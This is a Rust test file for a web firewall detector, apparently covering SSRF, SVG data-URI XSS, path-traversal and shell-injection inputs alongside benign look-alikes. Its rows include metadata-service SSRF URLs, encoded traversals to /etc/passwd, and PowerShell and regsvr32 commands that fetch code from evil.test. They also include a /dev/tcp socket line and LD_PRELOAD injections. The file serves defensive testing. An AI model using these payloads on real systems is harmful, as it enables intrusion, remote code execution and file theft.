//! Spellings the SSRF, data-URI and path detectors read that no other test
//! runs (#183), each with a benign look-alike.

use wafi_semantic::{Finding, Language, Tier, analyser};

fn found(lang: Language, value: &[u8]) -> Option<Finding> {
    analyser(lang).detect(value)
}

/// Every row is found at `tier` or above, naming `construct`.
fn assert_all(lang: Language, construct: &str, tier: Tier, rows: &[&[u8]]) {
    for row in rows {
        let got = found(lang, row);
        assert!(
            got.as_ref()
                .is_some_and(|f| f.construct == construct && f.tier >= tier),
            "{:?}: {got:?}",
            String::from_utf8_lossy(row)
        );
    }
}

/// Every row is found at `tier` or above.
fn assert_found(lang: Language, tier: Tier, rows: &[&[u8]]) {
    for row in rows {
        let got = found(lang, row);
        assert!(
            got.as_ref().is_some_and(|f| f.tier >= tier),
            "{:?}: {got:?}",
            String::from_utf8_lossy(row)
        );
    }
}

fn assert_none(lang: Language, rows: &[&[u8]]) {
    for row in rows {
        let got = found(lang, row);
        assert!(got.is_none(), "{:?}: {got:?}", String::from_utf8_lossy(row));
    }
}

#[test]
fn ssrf_addresses_that_wrap_to_internal_ones() {
    // A part or the whole address over its width, taken modulo it.
    assert_all(
        Language::Ssrf,
        "ssrf.loopback",
        Tier::High,
        &[b"http://383.0.0.1/admin", b"http://6425673729/"],
    );
    assert_all(
        Language::Ssrf,
        "ssrf.cloud_metadata",
        Tier::High,
        &[b"http://7147006462/latest/meta-data/"],
    );
    // Dotted versions and dates stay numbers.
    assert_none(
        Language::Ssrf,
        &[b"http://2025.10.12.1/", b"http://1000.1000.1000.1000/"],
    );
}

#[test]
fn ssrf_rebinding_and_address_names() {
    assert_all(
        Language::Ssrf,
        "ssrf.loopback",
        Tier::High,
        &[
            b"http://127.0.0.1.nip.io/",
            b"http://app.127-0-0-1.sslip.io/",
            b"http://a.b.127.0.0.1.nip.io/",
            b"http://www-127-0-0-1.sslip.io/",
            b"http://7f000001.c0a80001.rbndr.us/",
        ],
    );
    assert_all(
        Language::Ssrf,
        "ssrf.cloud_metadata",
        Tier::High,
        &[
            b"http://169-254-169-254.nip.io/latest/",
            b"//169.254.169.254/latest/meta-data/",
            b"http:\\\\169.254.169.254\\latest",
            b"http://169.254.169.254@evil.test/",
            b"http://metadata/computeMetadata/v1/instance/",
        ],
    );
    // Double-slash paths and public names with digits.
    assert_none(
        Language::Ssrf,
        &[
            b"//1/payments-portal-log/entry",
            b"http://[::1::]/",
            b"http://8.8.8.8.nip.io/",
            b"http://release-1.2.nip.io/",
            b"http://app.93.184.216.34.nip.io/",
        ],
    );
}

#[test]
fn ssrf_single_slash_files_and_nested_jars() {
    assert_all(
        Language::Ssrf,
        "ssrf.dangerous_scheme",
        Tier::High,
        &[
            b"file:/etc/passwd",
            b"file:/C:/Windows/win.ini",
            b"jar:http://evil.test/a.jar!/x",
            b"jar:file:/tmp/a.jar!/x",
        ],
    );
    assert_none(Language::Ssrf, &[b"url[file:/product/main]"]);
}

#[test]
fn data_uri_svg_that_runs_and_static_icons() {
    // `<svg onload=alert(1)>` and `<svg><script>alert(1)</script></svg>`.
    assert_all(
        Language::Xss,
        "xss.data_uri",
        Tier::High,
        &[
            b"data:image/svg+xml,%3Csvg%20onload%3Dalert(1)%3E",
            b"data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+",
            b"data:image/svg+xml;base64,PHN2Zz48c2V0IGF0dHJpYnV0ZU5hbWU9Im9ubG9hZCIvPjwvc3ZnPg==",
        ],
    );
    // A drawing only: `<svg xmlns='http://www.w3.org/2000/svg'><path d='M0 0h8v8z'/></svg>`.
    assert_none(
        Language::Xss,
        &[
            b"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cpath d='M0 0h8v8z'/%3E%3C/svg%3E",
            b"data:image/svg+xml;base64,PHN2ZyB4bWxucz0naHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmcnPjxwYXRoIGQ9J00wIDBoOHY4eicvPjwvc3ZnPg==",
        ],
    );
}

#[test]
fn path_traversal_by_overlong_and_confusable_separators() {
    assert_found(
        Language::Path,
        Tier::Medium,
        &[
            b"/scripts/..%c0%af..%c0%afwinnt/system32/cmd.exe",
            b"..%c1%1c..%c1%1cboot.ini",
            b"..%c0/..%c0/etc/passwd",
            b"..%e0%80%af..%e0%80%afetc/passwd",
            b"..%bg%qf..%bg%qfetc/passwd",
            b"..%u2215..%u2215etc%u2215passwd",
            b"%uff0e%uff0e%uff0f%uff0e%uff0e%uff0fetc/passwd",
            b"..\xc0\xaf..\xc0\xafetc/passwd",
            b"..\xe0\x80\xaf..\xe0\x80\xafetc/passwd",
            b"..\xef\xbc\x8f..\xef\xbc\x8fetc/passwd",
            b"..\xf0\x80\x80\xaf..\xf0\x80\x80\xafetc/passwd",
            b"/static/....//....//....//etc/passwd",
            b"/app/..;/..;/..;/etc/passwd",
        ],
    );
    // Accented and CJK text with slashes is no traversal.
    assert_none(
        Language::Path,
        &[
            "r\u{e9}sum\u{e9}s/2024/\u{65e5}\u{672c}.pdf".as_bytes(),
            b"/docs/v1.2.3/release-notes.html",
        ],
    );
}

#[test]
fn path_secrets_wrappers_and_static_assets() {
    assert_all(
        Language::Path,
        "path.sensitive_file",
        Tier::Medium,
        &[b"/app/.env.production", b"/site/.env~"],
    );
    assert_none(
        Language::Path,
        &[
            b"/app/.env.example",
            b"/webjars/META-INF/resources/webjars/jquery/3.7.1/jquery.min.js",
        ],
    );
}

#[test]
fn shell_powershell_and_windows_tools() {
    assert_found(
        Language::Shell,
        Tier::Medium,
        &[
            b"; &('i'+'ex') (gc x.ps1)",
            b"; iex (New-Object Net.WebClient).DownloadString('http://evil.test/a')",
            b"| invoke-expression (iwr http://evil.test/a)",
            b"& pwsh -nop -w hidden -enc SQBFAFgA",
            b"& sc create evil binPath= c:\\tmp\\x.exe",
            b"& regsvr32 /s /i:http://evil.test/x.sct scrobj.dll",
        ],
    );
    assert_none(
        Language::Shell,
        &[
            b"the powershell docs describe -NoProfile",
            b"sc 4f",
            b"cc: team@example.com",
        ],
    );
}

#[test]
fn shell_environment_overrides_and_network_devices() {
    assert_found(
        Language::Shell,
        Tier::Medium,
        &[
            b"x; LD_PRELOAD=/tmp/evil.so ls",
            b"x; BASH_ENV=/tmp/p bash -c true",
            b"x; IFS=, cat,/etc/passwd",
            b"x; exec 5<>/dev/tcp/10.0.0.1/4444",
            b"x && whoami",
        ],
    );
    assert_none(
        Language::Shell,
        &[b"search?q=a&env=prod", b"IFS=1; total=2"],
    );
}
